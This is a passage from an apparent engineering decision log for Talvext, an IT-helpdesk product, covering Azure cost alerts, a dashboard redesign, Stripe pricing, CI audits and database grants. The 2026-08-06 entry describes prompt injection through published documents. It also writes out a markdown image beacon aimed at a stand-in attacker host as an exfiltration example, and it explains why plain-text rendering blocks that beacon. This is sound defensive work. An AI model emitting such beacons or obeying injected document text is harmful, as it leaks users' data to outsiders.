restates recent days. Azure's own anomaly detection was looked at and not
used: it has no API to list anomalies, only an email rule that needs a
write role, and Talvext holds a read role on purpose.

**Decided: the email and the page cannot disagree.** The month to date in
the budget email comes from `summarizeCosts`, the function behind the
page's headline. The words for a day, an amount, a subscription and an
unusual day live in `src/lib/azure/format.ts`, which the page and the
emails both import. The page shows the same unusual day notice the email
sends, from the same rule.

**Decided: who hears what.** A budget alert goes to the notification email
whenever there is one: setting a budget is the opt in. The other two are
warnings nobody asked for by name, so they ride the problem email toggle,
as certificate warnings do. Discord gets all three whenever a webhook is
set, the standing channel contract.

**Decided: a ledger is stamped only when a send was attempted.** An org
with no address is not marked as told. The day it sets one, it hears about
a budget it is still over. The budget pane says which case the org is in
("One alert goes out…" or "Nobody is alerted… because no alert address is
set", with a link to Notifications), so the page promises only what the
sweep will do.

**Decided: changing the subject of an alert clears its ledger.** A new
password expiry clears the expiry ledger and a new budget clears the budget
ledger, in a BEFORE trigger on the admin's own update. The admin still
holds no grant to write a ledger column directly, which the isolation suite
proves for both new columns.

**Decided: the expiry warning is judged even when the pull failed.** An
expired password is the likeliest reason a pull fails, and that is exactly
when the admin needs the email.

**Open.** Migration 027 is applied to the local test database only. It must
be applied to the shared Supabase project before this merges, or the sweep
will ask for columns that are not there (the drift guard exists for exactly
this). No alert has been sent through the real email provider from this
branch; the sending path is the one certificate warnings already use.

---

## 2026-12-24 — Cloud costs gets its screens: a tab under Computers, a paste in connect step, and a chart with no script

**Decided.** Azure cost monitoring (BRD F23) had an engine since August and
no screen. It now has three, in the glass look, admin only:
`/dashboard/costs` (what the month has cost), `/dashboard/costs/connect`
(the connect step) and `/dashboard/costs/disconnect` (a confirm page). The
two August commits were carried onto this branch from
`azure-costs-pr1-vault-and-pull` unchanged; nothing in the vault, the pull or
migration 026 was edited.

**Decided: it is a page, not a setting.** Cloud costs is a third tab under
Computers, beside Monitors and Inventory. Settings is where things are set up;
this is read every week. A pane on Today was rejected for now: Today is for
what needs a person, and a normal month does not.

**Decided: what the page may claim.** The headline is the month so far in the
subscription's own currency. Subscriptions are never added together, and rows
in a second currency are left out rather than summed. The comparison is
against the same point last month, not all of it. A day with no row is drawn
as nothing, never as zero. After two days without a successful pull (the rule
already in costs.ts) the numbers stay and the page says since when Azure has
not answered. Budget states carry a shape and a word: Within budget, Close to
budget from 80%, Over budget.

**Decided: the connect step.** The admin copies one Azure CLI command (a
service principal with Cost Management Reader on one subscription, a secret
good for one year) and pastes back the appId, the tenant and the password.
The screens say "password" everywhere because that is the name Azure prints
the secret under. Order on submit: admin, then the plan, then the shape of
what was pasted, then one sign in against Azure, then the write. A refused
credential never reaches the database. The sign in proves the three values;
it cannot prove the cost role, which Azure can take minutes to hand out, so
that is left to the first pull and the page says so if it fails.

**Decided: nothing pasted goes in the address bar.** A refusal comes back as
form state (useActionState), not as query parameters, which breaks from the
`?error=` idiom the other settings forms use. The reason is what is on this
form: a tenant id, an appId and a password. The password is never sent back
to the browser at all, so a refused form asks for it again. Links name a
subscription by its last twelve characters or by the connection's row id,
never by the whole subscription id. Refusal messages are built from the HTTP
status alone, in the form's own words.

**Decided: replacing a password.** The same service principal with a new
password updates the row in place (the update grant covers exactly the secret
and its expiry), so the budget and the sweep's ledgers are untouched. A
different service principal for the same subscription replaces the row and
carries the budget across. One consequence, recorded and not solved: an in
place replacement does not reset last_pull_at, which no user session may
write, so the next pull is the next UTC day. An admin who wants it now can
disconnect and connect again.

**Decided: disconnect asks first, and needs no plan.** It is a confirm page
(the release address idiom). The action checks the admin and nothing else: an
org whose plan lapsed must still be able to take its credential back out. The
page also says what it does not do, which is remove the app registration on
the Azure side.

**Decided: the chart.** One series, so one color (the primary blue, run
through the dataviz validator against the dark ground) and no legend. It is
drawn on the server as plain boxes, with no chart library and no script.
Hovering a column shows its day and amount through the browser's own tooltip
(the title attribute). A drawn hover card was built first and taken out: one
that cannot be dismissed or hovered fails WCAG 1.4.13, and fixing that needs
script. The columns are not keyboard stops: thirty one of them would bury
the page's real controls, so the same numbers sit in a table under the chart
that opens with the keyboard, and the chart itself is one labelled image to
a screen reader.

**Decided after an independent review of the uncommitted work.** A second
reader found no fault in how the password is handled or in who may do what,
and eleven gaps elsewhere. What changed because of it:

- The daily cost read is paged. The API stops at 1000 rows without an error
  and the rows are in day order, so an org with many subscriptions would
  have lost its newest days and seen a month to date that was too low.
- A month Azure has not reported yet is never shown as $0. The headline
  says "Nothing for December yet" and what last month came to, and the
  budget is not compared until there is a number to compare.
- A connection that answered once with no costs and then went quiet says
  so ("Azure has gone quiet"), instead of reading as healthy.
- A net credit is its own row, "Credits and refunds", with no bar, so the
  list under the headline adds up to the headline.
- The budget percent is rounded down, so 79.6% never reads as "80%" beside
  "Within budget". The budget field accepts a plain amount only: "1,5" is
  refused instead of saved as 15, and so are exponents and anything under
  a cent.
- The chart's axis can no longer round to zero on a month of tiny costs.
- A hidden id that is not a row id goes back to the page, not to Postgres.
- An expiry date the admin cleared stays cleared after a refusal.

Left as it is, on purpose: replacing a service principal is a delete and
then an insert, not one transaction. Making it atomic needs a database
function, which is a migration of its own. The cost of a failure between
the two is that the admin connects again; the cost history is untouched.
Also left: the tab strip sits above the headline on the glass pages and
under it on Monitors and Inventory, which are not in the glass look yet.
That settles when the Computers pages are rebuilt.

**Open.** Budget alert emails and password expiry emails are not built; the
columns exist and nothing sends, and the copy promises neither. The screens
have not been opened in a signed in app, because this machine has no
`.env.local`: what was checked is server rendered pages with sample data in a
real browser, the unit tests, and the isolation suite against local Postgres.
A signed in pass with axe is still owed. Nobody has run the connect step
against a real Azure subscription from this screen.

---

## 2026-12-24 — The redesign starts: Today replaces the Overview, and the admin menu becomes four doors

**Decided: the feature era reopens, on its own branch.** CLAUDE.md's current
phase says the feature era is behind us. The owner reopened it on 2026-12-23
with a redesign whose one idea is that Talvext should be the technician that
already handled it, not a dashboard somebody has to check. All of it is built
on the `v2` branch. Nothing from it is merged or deployed without the owner's
review, and the Phase 0 and Phase 1 rules stand unchanged.

**Decided: Today replaces the Overview at `/dashboard`.** The admin home now
answers one question, whether anything needs the IT person, in its headline,
then gives each thing that does a pane of its own with one button: open
incidents first, then tickets nobody has picked up. A ticket raised for
an outage that is still open folds into that outage's pane. Tickets in
progress are one quiet line, because they are already somebody's. Under that
sits what recovered today with nobody acting, on the organization's own
clock. The KPI strip, the monitor panel, the ticket queue and the activity
feed are gone from the home page; the pages they summarized are unchanged.

**Decided: Today wears the landing page's look, not the admin list look.**
The first build laid Today out like the other admin pages: a small title and
flat rows of equal weight. The owner rejected it on sight as generic. Today
now follows the prototype the owner approved: the landing page's cable video
behind the content column, a display size headline that is the answer, and
glass panes (`.glass-pane`, a deeper and more blurred sibling of `.glass`, in
globals.css). Counts and durations are written as sentences, not joined
fragments. The video is pinned inside the content column, never over the
sidebar, plays only when motion is allowed, and shows its poster otherwise.
The other dashboard pages keep the flat card look until each is redesigned in
turn, so for a while Today and its neighbors will not match. That is known.

Three things came from looking at the products this one competes with
(Zendesk, Jira Service Management, incident.io, the AWS health page). A
request names who asked, resolved through the same lookup the ticket queue
uses. The headline carries how long ago monitoring last ran, and says nothing
when that cannot be claimed. And only the first four things that need a
person get a pane; past that the rest are rows in one pane, because a wall of
panes hides the page on a bad day.

**Decided: the admin menu is Today, Computers, Library, Settings.** Down from
eight items. Incidents and Tickets sit behind Today. Monitors and Inventory
sit behind Computers, joined by a two tab strip written the way the Settings
tabs are. Documents is relabeled Library for admins. No route moved, so every
link and Stripe return URL is untouched. Two hand run browser scripts that
looked for the old menu items were updated to the new doors
(tests/e2e/dashboard-sidebar.spec.mjs, tests/e2e/inventory.spec.mjs). The
member menu is unchanged.

**Reversed: Billing leaves the menu.** The 2026-08-07 entry below gave Billing
a menu item of its own as the one exception to the settings rule. That
exception is withdrawn. Billing is a Settings tab again and nothing else; the
page, its route and its tests did not change.

**Kept: the stale sweep rule.** When monitoring has not run, the headline says
system health is unknown and never "All calm", whatever the lists say. This is
the Overview's regression guard carried over, and tests/today.test.ts pins it.
A monitor that failed one check with no incident open yet also blocks "All
calm": the headline says nothing needs you yet and that Talvext is checking
again, and it drops that promise when monitoring has stopped. An organization
with no monitors is told there is nothing to watch yet, not that all is calm.

**Not built yet, on purpose.** Fixes, fix levels and a helper on the computer
are later steps of the redesign and BRD section 6.4 still rules endpoint
agents out, so that ruling has to be revisited before the helper step. Today
shows nothing that would need them. The staff screen and three landing page
fixes follow as their own slices.

**Affects.** A new admin page needs a home behind one of the four doors: add
its route to that item's `also` list in nav-items.ts, or the menu shows
nothing lit while an admin is on it. tests/dashboard-nav.test.ts pins this
for the seven admin sections that exist today; a new one has to be added to
that list by hand. The staff view an admin can open (`/dashboard/help`) and
the chat page light nothing, on purpose: they are the staff side, not one of
the four doors.

**Decided: the staff home is one screen with one action.** The Help home
offered seven choices before help arrived: an ask box, two buttons, a
documents link and four topic tiles. It is replaced at the same address
(`/dashboard/help`) by a greeting, one text box titled "What is wrong?" with
one button, and a pane called Lately that shows what became of the person's
own latest four requests. Documents, the full request list and the assistant
are quiet doors at the foot. The page wears the same glass look as Today, and
the two now share one kit (`src/app/dashboard/_shell/glass.tsx`) so they
cannot drift apart.

Three choices inside that are worth knowing:

- **One text box, no subject line.** A request still needs a summary and a
  description in the database. The summary is made from the first sentence
  of what the person typed (`titleFromMessage`), and the whole message is
  kept as the description. The two question form at `/dashboard/help/ticket`
  stays for requests that start from an incident or a chat, which arrive
  with both already filled in.
- **The page never says the person's computer works.** The plan's sketch had
  the line "Your computer is working normally." Talvext does not watch staff
  computers (BRD 6.4 still rules out an agent on the machine), so that
  sentence would have no source. The headline says at most that nothing is
  known to be down, and only while monitoring is fresh. When an incident is
  open it says IT already knows, in plain words, with no link, because a
  member cannot open incident detail.
- **The assistant moved from the top of the page to a door at the foot.**
  The rules for when it appears are unchanged: only when asking is open, with
  the same plain notes when the month's answers are spent or it is
  unavailable, and the same pointer to settings for an admin with no key.

**Decided: the cable video does not show on phones.** The owner's call after
seeing Today on a phone, where the cables crowded the headline. Below the
`md` width both Today and the staff home sit on the plain dark ground with
their glass panes. The video is not downloaded there either: it does not
preload, and playback starts only on a wide screen with motion allowed.
`tests/staff-home.test.ts` holds that in place.

**Open.** The page behind Library still titles itself Documents, and the two
pages behind Computers title themselves Monitors and Inventory. README.md and
docs/DEMO.md still walk the old Overview. Both wait for the owner's review of
the redesign before they are rewritten.

---

## 2026-08-10 — Azure cost monitoring stores the first customer cloud credential, under the full BYOK posture

**Decided.** Azure cost monitoring (BRD F23, pulled forward from Phase 3)
connects a customer subscription through a service principal the admin mints
with one Azure CLI command, scoped to Cost Management Reader and nothing
wider. The client secret goes into the existing AES vault exactly like a
BYOK key: encrypted in the application layer before it reaches Postgres,
ciphertext withheld from the authenticated SELECT grant, decrypted only in
one service role module (src/lib/azure/credential-vault.ts, on the admin.ts
allowlist), never readable back through any surface, never logged. A
multi tenant OAuth connect button is deliberately not built; it is recorded
in docs/future_update.md as the someday upgrade.

**Decided: writes.** Connect, reconnect, and the monthly budget are
authenticated admin writes through RLS with column grants, the migration 007
idiom, so the audit triggers record the acting admin. The pull ledgers
(last_pull_at, last_pull_status, last_success_at) and the budget alert dedup
stamp (budget_alerted_for_month) hold no authenticated write grant at all,
the migration 017/020 posture: the sweep is their only writer, and an org
cannot forge freshness or replay an alert. Rollups (azure_daily_costs) are
service role written, admin read, and deliberately carry no foreign key to
the connection row: disconnecting deletes the credential and keeps the cost
history.

**Decided: the pull.** One attempt per subscription per UTC day, riding the
five minute sweep behind a last_pull_at due check; no new scheduler, no new
cron entry (the digest precedent). One token request plus one Cost
Management query per pull, no retries (the platform key resilience rule); a
failure stamps the ledger, shows as an honest staleness banner, and is never
an incident and never fails the sweep. The window re-covers the previous
month through today on every pull because Azure restates recent days as
metering settles; the rollup upsert is idempotent for the same reason. Reads
are admin only, both tables: spend is money data, scoped like billing, not
like uptime.

**Decided: packaging.** The feature is Business tier, expressed as a
cloudCosts boolean on the frozen plan matrix. There is no custom plan in the
resolver; Custom is sold as a Business subscription (the pricing page's
contact lane), so the boolean covers it. Free and Basic never store a cloud
credential: the connect action refuses before any write, and the sweep's
entitlement gate stops pulling the moment a plan lapses while leaving the
credential row intact.

**Affects.** Any future cloud provider port (AWS, GCP) inherits this shape
wholesale: the same vault, the same ledger posture, the same one pull a day,
the same disconnect-keeps-history rule. The audit vocabulary grew
azure_connected, azure_disconnected, azure_budget_changed, with the budget
amount never in the detail.

---

## 2026-12-25 — CI audits dependencies, and the audit starts from zero

**Found.** CI had a secret scan and no dependency audit. Running one by hand
on main reported 22 known advisories: 3 critical, 9 high, 10 moderate. The
framework itself was one of the critical ones. A second finding from the
same check up: GitHub had disabled the scheduled heartbeat workflow for
inactivity, so the outside watcher had not run since 2026-11-08.

**Decided: bring the tree to zero first.** next and eslint-config-next move
from 16.2.11 to 16.5.3, playwright from 1.54.1 to 1.66.1, vitest to 4.1.12,
and the transitive packages are refreshed within their existing ranges.
`npm audit` now reports nothing. A gate added on top of a red tree would
have been switched off within a week.

**Decided: a `dependency-audit` job in CI.** It fails a pull request on a
high or critical advisory in a package that ships to users. Advisories in
dev tools are written to the run summary and do not block. The split is
deliberate: a new advisory in a lint plugin should not stop an unrelated
fix from merging, but a hole in what customers run should.

**What this costs.** A new advisory published against a production package
turns every open pull request red until it is fixed. That is the intended
behavior. The job only runs when CI runs, so an advisory published during a
quiet week is not seen until the next pull request.

**Not verified.** The Playwright specs in tests/e2e were not run against
1.66.1: they need a signed in app and a downloaded browser, and they are not
in CI yet. The lock file was written with npm 11 because npm 10.9.9 crashed
while resolving the vitest update; `npm ci` with npm 10 installs it cleanly,
which is what CI does.

**Open.** The heartbeat workflow has to be enabled again by hand
(docs/RUNBOOK.md, section 1).

---

## 2026-08-07 — No single click moves money: the add on change confirms first, with Stripe's own numbers

**Decided.** The add on button on the billing screen is a link, not a
submit. It lands on a confirmation page (the release address idiom) that
shows what the change actually costs, fetched from Stripe's invoice preview:
the next invoice's real total with prorations included, and the recurring
monthly total after the change. Only the Confirm button submits the action
that edits the subscription. The preview is best effort: if the call fails,
the page renders the plain arithmetic and the confirm still works, because a
decorative number must never outrank the customer's intent.

**Why.** The first live test proved the problem: one click on Add AI Chat
changed the subscription immediately, and the first sight of the combined
$54 was on an invoice rather than on a screen asking permission. That is the
silent charge shape the frozen pricing's anti patterns forbid, arrived at
through UI rather than through the cap. A Stripe hosted checkout cannot fix
it, because Checkout creates subscriptions and cannot append an item to an
existing one; the confirmation therefore lives in the app, with Stripe
supplying the numbers.

**Affects.** Any future control that changes what an org pays inherits the
rule as stated in this entry's title: a click may open a page that asks, and
only a page that has said the real amount may carry the button that commits.

---

## 2026-08-07 — Subscription management: the portal is configured in code, the add on toggles in app, and Billing joins the nav

**Decided: the portal configuration is code.** What the Stripe customer
portal offers subscribers is a configuration object, and hand building it in
the dashboard is the same trap as hand building the catalog. It now lives in
src/lib/billing/portal-config.ts, the seed philosophy applied to the portal:
plan switching across exactly the three plan prices, cancellation at period
end (the subscriber keeps what they paid for; entitlements drop when the
deletion event lands), invoice history, card updates, and the real legal
pages linked. The portal action passes the configuration id explicitly and
creates the configuration when none exists, so the portal never depends on
whatever a dashboard default happens to be, and the seed script creates it
ahead of the first subscriber.

**Decided: the AI add on is managed in app, not in the portal.** Stripe's
portal cannot manage a second subscription item, so the add on would have
been unreachable after checkout. A toggle on the billing screen adds or
removes it on the live subscription with prorations, Basic and active only.
The WEBHOOK remains the one entitlement writer: the toggle edits the
subscription, the updated event lands the state, and the screen shows
pending until it does, exactly the checkout pattern. The screen also says
the one sharp edge out loud: with the add on attached, the portal cannot
switch plans, so remove it first.

**Decided: Billing joins the admin nav.** The settings rule (Settings is the
gear, the nav holds destinations) gets its one deliberate exception: the
billing page stays a settings tab by route, and admins also reach it from
the nav, because money deserves a first class door. Same page, two doors; no
route moved, so tests, links, and Stripe return URLs are untouched.

**Affects.** Changing what subscribers can do to their own subscription now
means editing portal-config.ts or the toggle action, both reviewed and both
pinned by tests/billing-portal.test.ts; the dashboard is never the place.
The entitlements resolver now exposes the subscription id for the toggle's
use. Everything stays inside the frozen pricing and the live gates of the
2026-08-07 F13 entry below.

---

## 2026-08-07 — Enforcement: BYOK always wins, the meter is the transcript, and the org gate is per person at first data access

**Decided: key precedence and the managed path.** When an org has any BYOK
key, chat runs on it: free, uncapped, never metered, exactly as before F13.
The managed path exists only for orgs with NO key whose plan includes
answers, runs on one platform key (Anthropic, `PLATFORM_ANTHROPIC_API_KEY`,
server only), and is metered per assistant answer. The escalation draft
stays BYOK only: a managed answer is something a person asked for, a draft
is decoration, and its existing deterministic fallback already covers the
keyless case.

**Decided: the meter is the transcript.** A managed answer is counted by the
chat_messages row that IS the answer (`key_source = 'platform'`, migration
024), bucketed by the org's one authoritative timezone, exactly as the F11
usage screen counts. No separate counter exists to drift or to reset: user
sessions hold no write verb on chat_messages, so the meter's inputs are as
unforgeable as the transcript. Two requests racing at the last included
answer can both land and write one answer over; the overage is absorbed,
never charged, because the recorded anti patterns (silent failure, automatic
upgrade, overage charges) outrank a one row overshoot. At the cap the send
path refuses with plain copy pointing at the Get Help ticket door, and the
chat surfaces say the same before anyone types.

**Decided: the digest gate lives in the sweep AND the settings.** The cron
sweep skips unentitled orgs before the due check and before the ledger
stamp, so a lapsed plan sends nothing even with a stale enabled flag, and
the morning an org upgrades, that day's digest still counts as owed. The
settings screen replaces the controls with the upgrade path for free orgs,
and the save action refuses a posted form the same way, in the same words.

**Decided: the monitor limit is enforced in the data layer.** The migration
003 insert policy is member wide on purpose, so a page level gate would
guard only the admin UI. `createMonitor` counts under the caller's own RLS
and refuses past the limit with upgrade copy. Deletion never blocks, and
alerts on existing monitors never pause: limits are packaging, not
capacity.

**Decided: the org allowance is per person, enforced at first data access.**
Clerk owns org creation end to end (hosted widgets, no pre creation server
hook), and its webhook fires after the org exists, where a refusal only
makes Clerk retry forever. So the seam the spec preferred cannot express
the rule, and the recorded fallback applies: the dashboard layout checks
the viewer's allowance (the highest orgLimit across every org they belong
to, so Business staff inherit ten from the Business org's membership) and
shows a clear screen in place of the page for memberships past it, oldest
memberships first. Nothing is deleted; other members are unaffected; the
switcher remains reachable. The single org majority costs one extra count
query per dashboard render. Said precisely: this is packaging enforcement,
not a security boundary. The viewer is a legitimate member of the org, the
page's own server render may still execute beside the layout, and RLS
remains the boundary for what any session can read; the screen gates use of
the product, which is what a plan limit is.

**Known gap, recorded not improvised: Business sibling orgs resolve free
entitlements.** The pricing sells Business as ten organizations with
everything in Pro, but entitlements are resolved per org and the other nine
orgs have no billing row, so today they resolve as free tier. Linking
sibling orgs to a Business subscription (a billing group) is its own task
and a blocker on SELLING Business, recorded here so the gap is a decision
and not a surprise. Test mode makes this safe to ship now.

**Affects.** The chat surfaces, the sweep, monitor creation, and the
dashboard layout all read the one resolver. The M4 audit item is closed:
the org level ceiling exists and is the entitlement. PR 4's pricing page
states nothing this entry does not already enforce or record.

---

## 2026-08-07 — The billing screen: admin gated for v1, the success redirect is never trusted, and clickwrap is live

**Decided: billing is admin gated, owner activation is deferred.** The
billing tab uses the same requireAdmin gate as every settings surface, so
any org admin can subscribe, open the portal, and cancel. The BRD's owner
role exists in the vocabulary (org_members.role) but is assigned nowhere in
app, and giving billing an owner only gate would first require in app role
management for promoting someone to owner. That is its own task; shipping
billing behind a role nobody can hold would ship billing nobody can use.
When owner management exists, tightening the gate is a one line change in
one place.

**Decided: the webhook is the entitlement authority; the redirect is a
hint.** After Stripe Checkout sends the browser back with `checkout=success`
the screen does not upgrade anything. It renders whatever
`org_billing` says, and while the webhook has not landed it says pending and
refreshes itself briefly (bounded, then degrades to a static page). A forged
or replayed success URL therefore changes nothing: the only writer is the
signature verified webhook.

**Decided: clickwrap is live, org level, versioned by effective date.** The
checkout action refuses to create a Stripe session until the acceptance
checkbox arrives with the form, then records `clickwrap_accepted_at` and
`clickwrap_terms_version` on the org's billing row BEFORE the session is
created. The version is the terms' effective date, exported as
`TERMS_EFFECTIVE` next to the document itself and cross checked by test
against the date written inside it. Acceptance is recorded against the org,
the entity that pays, by an admin acting for it, which is what the terms
themselves say acceptance on behalf of an organization means. This
discharges the 2026-08-03 browsewrap entry's debt on schedule: clickwrap
arrived with billing.

**Affects.** The first paid plan is unblocked legally (with attorney review
retired per the entry below). Owner activation is a named future task, not
an accident of omission. PR 3 builds enforcement on the same resolver this
screen renders from.

---

## 2026-08-07 — F13 billing: the pricing is frozen, Stripe runs under the agency account in test mode, and attorney review is retired as a launch gate

**Decided: the pricing.** Five tiers and one add on, frozen here; a change to
any number below is a pricing decision that supersedes this entry, never a
code cleanup.

- **Free**: 1 organization, 2 monitors, tickets, incident alerts, BYOK chat.
  Alerts are ungated forever on EVERY tier; a monitoring product that holds
  an outage notification hostage is the anti pattern this line forbids.
- **Basic, $39/month**: 1 organization, 15 monitors, status page, daily
  digest, SSL expiry warnings, maintenance windows. The copy says "for
  offices up to around 20 staff"; the staff count is marketing language and
  is NEVER enforced. Seats are never metered anywhere in the product.
- **Pro, $79/month**: 1 organization, everything unlimited (documents with
  audience targeting, inventory, audit log, unlimited monitors), plus 300
  managed AI answers per month included.
- **Business, $199/month**: up to 10 organizations, everything in Pro, AI
  included; described as managing every client or location from one account.
  The word MSP does not appear in customer copy.
- **Custom**: contact us (a mailto for now), no price shown.
- **AI Chat add on, $15/month**: 300 managed answers, attachable to Basic
  only; Pro and Business already include the allowance.

**The cap behavior, recorded as anti patterns.** Hitting the managed AI cap
degrades to the Get Help ticket door with plain copy. Never a silent failure,
never an automatic upgrade, never overage charges. BYOK chat remains free and
uncapped on every tier; the cap governs the platform key path alone. This
lands the org cost ceiling the August audit called M4 and the 2026-08-06
entry below deferred to this design: the ceiling is the entitlement, enforced
in F13 PR 3 against the F11 counters, authoritative in the database.

**Decided: the Stripe account.** Talvext bills under the owner's existing Stripe
account rather than a fresh one. What makes that presentable is the statement
descriptor: it is set to TALVEXT in the Stripe dashboard by hand, so a
customer's card statement names the product they bought, not the account
holder. That
dashboard click is a human act and one of the live gates below.

**Decided: live mode is a human switch, and everything in this repo is test
mode.** The code, the seed script (scripts/stripe-seed.ts refuses a live key
outright), the webhook, and every checked in key name run against Stripe test
mode. Going live requires, in order: the clickwrap gate shipped and working
(F13 PR 2), the TALVEXT statement descriptor set in the dashboard, and an
explicit operator go ahead. No code path, cron, or migration flips any of
those; they are decisions a person makes.

**Superseding: attorney review is retired as a launch gate.** The 2026-08-03
legal pages entry made signing a customer contingent on professional review
of the terms. That contingency is lifted as a deliberate, recorded risk
acceptance: LLC formation is the operative protection being pursued, and the
review may happen someday, but it no longer blocks taking payment. What does
NOT change: the transparency note on /terms and /privacy stays exactly as
written until a review actually happens (its own entry stands), and the
clickwrap requirement from the browsewrap entry is unchanged and becomes real
in F13 PR 2. Honesty about the review's absence is the mechanism that makes
its retirement as a gate tolerable.

**Also decided, the schema posture.** Entitlements live in `org_billing`,
webhook written on the service role like the Clerk sync, admins read their
own org's row, no user session holds a write verb, and an org with no row is
free tier by definition (migration 022). Clickwrap acceptance is recorded on
the org's billing row, the entity that pays, before any checkout session is
created. Effective entitlements resolve through
`src/lib/billing/entitlements.ts` and nowhere else.

**Affects.** F13 PRs 2 through 4 inherit all of it: the billing screen and
checkout (clickwrap before session, webhook as the entitlement authority),
enforcement (the degrade behaviors above), and the public pricing page (which
ships unlinked until the live gates pass). The 2026-08-06 M4 deferral below
is resolved by this entry.

---

## 2026-08-06 — Plain text chat rendering is a load bearing security control, and the org cost cap waits for Stripe

**Decided.** The assistant's output renders as plain React text nodes in every
chat surface, and that is now a security invariant, not a styling choice.
Adding rich rendering (markdown, HTML, autolinking, clickable anything) to chat
bubbles later is a SECURITY REDESIGN requiring a fresh exfiltration analysis,
not a styling change. `tests/chat-plain-text-render.test.ts` is the guard: it
renders hostile assistant output through the real transcript component and
fails the build if a script tag, an image, a link, or markdown emphasis ever
comes out as markup instead of escaped text, and it fails if any chat surface
imports interpretation machinery.

**Why.** The August audit (docs/AUDIT_2026_08.md, M1) established that chat
grounding is injectable by a hostile published document: the boundary between
instructions and reference text is a sentence an author can restate, so a
compromised admin can steer what the assistant says. The reason that caps out
at social engineering instead of automatic data exfiltration is the render:
the standard RAG exfiltration primitive is a markdown image beacon
(`![](https://attacker/?d=...)`) that fires a request the moment the reply
renders, and in Talvext it renders as literal characters a human would have to
retype. That property arrived as a by product of the non streaming plain text
design; nothing protected it, which meant a well meaning "make chat prettier"
PR could silently convert M1 from a content problem into a data exfiltration
channel. Now the property is named, tested, and owned.

**Also decided: the org level chat cost cap (audit M4) is deliberately
deferred to the Stripe entitlement design (F13).** A real spend ceiling is an
entitlement question: what an org is allowed to consume is exactly what a plan
defines, so building a standalone cap now would be redone the moment billing
exists. The per user throttle (30 per minute per org user, now covering the
escalation draft path too) remains the interim guard, with its per instance
limitation recorded in the 2026-07-30 rate limits entry. The deferral is a
choice, not an oversight: revisit it in the F13 design conversation before any
paid tier ships.

**Affects.** Any future chat UI work: rich rendering proposals start from the
exfiltration analysis, not from CSS. The F13 design conversation inherits M4.
The audit's remaining accepted items (CSP as a separate task, the
REFRESH_TOKEN_SECRET removal as an operator action) are tracked in
docs/AUDIT_2026_08.md, not here.

---

## 2026-08-04 — The monitors write grants are column scoped, and sweep state is sweep owned by grant

**Decided.** Migration 020 (certificate expiry alerts) converts the
authenticated write grants on `monitors` from table wide to column lists:
insert reaches `org_id, name, url, interval_seconds, active`, update reaches
`name, url, interval_seconds, active`, and nothing else. The immediate
reason was the two new certificate columns, `cert_expires_at` and
`cert_alerted_threshold`, which are sweep owned ledgers no user session may
write. But the conversion carries a deliberate side effect worth its own
entry: `last_status`, `last_checked_at`, and `failing_since`, which had
been service role territory by convention only since migrations 003 and
004, are now service role territory by grant.

**Why it matters.** Until now, a compromised or misused app role
credential, any authenticated session, could write `last_status = 'up'` on
its own org's monitors and the dashboard would repeat the lie. Monitor
status is telemetry the product vouches for, and after this change the
database refuses the forgery with a privilege error instead of trusting
the caller. The same argument covers the certificate columns from birth: a
writable expiry would let a user fabricate warnings, a writable ledger
would let one replay or suppress them.

**What it constrains.** Any future column on `monitors` that user sessions
should write must be added to the grant lists explicitly; nothing is
inherited from the table any more. That is the point: the writable surface
of the table is now a statement in the migration, not a default. The
pattern is the one migration 017 set on `org_notification_settings`
(`digest_last_sent_on`), and the isolation suite proves both the refusals
and the survival of the legitimate write shapes.

---

## 2026-08-04 — Reversal, same day: the Cloudflare proxy is off, talvext.com is DNS only

**Decided.** This supersedes the entry below it. `talvext.com` resolves
directly to Vercel: both Cloudflare records are DNS only, and the proxy
layer is deliberately off. The orphaned `chat-api-limit` rule is deleted
rather than left showing Active, per the rule the earlier entry itself
states: protection that looks on but is not is worse than none.

**Why the reversal.** The layers that actually fit the risk were already in
place before the proxy: the spend bearing path (chat) sits behind sign in
and an org's own provider key, the application limits every user to 30
messages a minute, and Vercel's baseline DDoS mitigation fronts everything.
The one thing the proxy added on the free plan, a single edge rate limiting
rule, never passed its burst acceptance check, and a day of configuration
attempts produced an unconditional block rule (deleted before it could break
chat) and a rule that matched nothing. An unverified edge rule is exactly
the coverage that does not exist, and the proxy's standing costs (a
permanently misconfigured domain check in Vercel, a foreign edge
certificate, a Bot Fight Mode trap waiting for the Clerk webhook) bought
nothing real in exchange.

**What survives from the superseded entry.** Machine traffic still targets
`talvex-chi.vercel.app` directly: that rule was defense against anything
sitting in front of the domain, and it stays true whether anything does.
Clerk's future DNS records still must be DNS only, because the zone still
lives at Cloudflare and its records default to Proxied. Bot Fight Mode
stays off.

**If the proxy ever comes back** (real observed abuse is the trigger, per
the rate limiter's own header comment), the superseded entry below is the
checklist: Full strict TLS, the burst acceptance check before any edge rule
is trusted, and the webhook already out of the blast radius.

---

## 2026-08-04 — The Cloudflare proxy stays in front of talvext.com

**Decided.** `talvext.com` is served through the Cloudflare proxy (orange
cloud), not DNS only, because the free edge layer buys what the application
cannot provide: distributed rate limiting and DDoS absorption in front of
Vercel. The in memory limiters (chat at 30 a minute per user, status and
health at 60 a minute per IP) are per server instance by design and their own
header says they do not stop a distributed attack; the edge does.

**The settings the proxy requires:**

- SSL/TLS mode **Full (strict)**. Flexible loops against Vercel and plain
  Full accepts any origin certificate. Verified externally 2026-08-04: apex
  200, `www` 308 to the apex, health and legal pages serving.
- The free plan's single edge rate limiting rule goes to `/api/chat` (more
  than 10 requests in 10 seconds per IP, block), because chat is the only
  surface that spends money per request. **Its acceptance check is a burst
  test: 15 rapid requests against `/api/chat` must end in Cloudflare 429s.
  As of this entry the deployed rule fails that check** (the path value
  appears to carry a trailing space, so it matches nothing), which means it
  counts as no protection until a burst passes; the application's own
  limiters stand alone meanwhile. A rule that shows Active while matching
  nothing is worse than none, so it gets repaired or deleted, never left.
- **Bot Fight Mode stays off.** On the free plan it applies globally and no
  rule can exempt a path. Turned on, it would challenge Clerk webhook
  deliveries after the production migration, which does not error, it
  silently stops org sync: the `docs/DEPLOY_LOG.md` Fault 2 shape.

**The standing rule that makes the proxy safe: machine traffic never crosses
it.** The cron scheduler, the external watcher, and the future Clerk
production webhook all target `talvex-chi.vercel.app` directly, so no
challenge, cache, or edge rule can ever sit between the platform and its own
machinery. The runbook's section 7 records this for the webhook step.

**Accepted costs.** Vercel's domain check reports talvext.com as
misconfigured forever (it cannot see through the proxy), the browser shows a
Cloudflare edge certificate rather than a Vercel one, and every future DNS
record on the zone, including Clerk's CNAMEs, must be created DNS only
because Cloudflare defaults to Proxied.

---

## 2026-08-03 — Renamed to Talvext, and the naming rule that makes it the last rename

**Decided.** The product is named Talvext, the third and final name after
